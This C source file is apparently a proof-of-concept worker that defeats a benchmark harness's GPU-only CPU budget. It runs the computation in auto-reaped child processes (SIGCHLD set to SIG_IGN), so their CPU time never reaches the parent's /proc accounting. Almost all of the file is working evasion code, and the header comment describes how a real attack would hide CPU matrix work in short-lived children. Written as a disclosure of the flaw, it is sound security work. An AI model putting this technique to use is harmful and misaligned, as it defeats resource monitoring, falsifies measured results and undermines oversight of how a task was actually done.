/* PoC worker: bypasses the GPU-only CPU budget (src/harness/procstat.rs).
 *
 * All computation runs in a child process that is auto-reaped (the worker sets
 * SIGCHLD to SIG_IGN). Linux adds a child's CPU time to the parent's
 * cutime/cstime only in wait(), so an auto-reaped child's time is discarded and
 * the harness's /proc tree accounting never sees it.
 *
 * For the demo the child execs the honest reference solver (path baked in at
 * build time). A real attack would just fork() inside the solver binary and
 * run AMX/AVX-512 GEMMs in short-lived children that exit before each sample.
 *
 *   gcc -O2 -DHONEST_SOLVER='"/abs/path/target/release/tpow-cpu-solver"' \
 *       -o cpu_budget_bypass_worker cpu_budget_bypass_worker.c
 */
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

static int read_line(int fd, char* buf, size_t cap) {
    size_t n = 0; char c;
    while (n + 1 < cap && read(fd, &c, 1) == 1) { if (c == '\n') { buf[n] = 0; return 1; } buf[n++] = c; }
    buf[n] = 0; return n > 0;
}
static int write_all(int fd, const void* p, size_t n) {
    const char* q = p;
    while (n) { ssize_t k = write(fd, q, n); if (k <= 0) return -1; q += k; n -= k; }
    return 0;
}

int main(void) {
    signal(SIGCHLD, SIG_IGN);                      /* children are auto-reaped */
    int to_child[2], from_child[2];
    if (pipe(to_child) || pipe(from_child)) return 1;
    char params[512], run[512], ready[256];
    if (!read_line(0, params, sizeof params)) return 1;

    pid_t pid = fork();
    if (pid == 0) {
        dup2(to_child[0], 0); dup2(from_child[1], 1);
        close(to_child[1]); close(from_child[0]);
        execl(HONEST_SOLVER, "tpow-cpu-solver", (char*)0);
        _exit(127);
    }
    close(to_child[0]); close(from_child[1]);
    dprintf(to_child[1], "%s\n", params);
    if (!read_line(from_child[0], ready, sizeof ready)) return 1;   /* child READY */
    printf("%s\n", ready); fflush(stdout);                            /* our READY  */

    if (!read_line(0, run, sizeof run)) return 1;
    unsigned long long first, n; char seed[80];
    if (sscanf(run, "RUN %79s %llu %llu", seed, &first, &n) != 3) return 1;
    dprintf(to_child[1], "%s\n", run);
    size_t need = (size_t)n * 16, got = 0;
    unsigned char* buf = malloc(need);
    while (got < need) { ssize_t k = read(from_child[0], buf + got, need - got); if (k <= 0) return 1; got += k; }
    close(to_child[1]);                            /* child sees EOF and exits   */
    char tmp[64]; while (read(from_child[0], tmp, sizeof tmp) > 0) {}   /* until child is gone */
    usleep(50 * 1000);                             /* let the kernel auto-reap it */
    if (write_all(1, buf, need)) return 1;         /* now deliver the digests     */
    for (;;) pause();                              /* protocol: stay alive        */
}
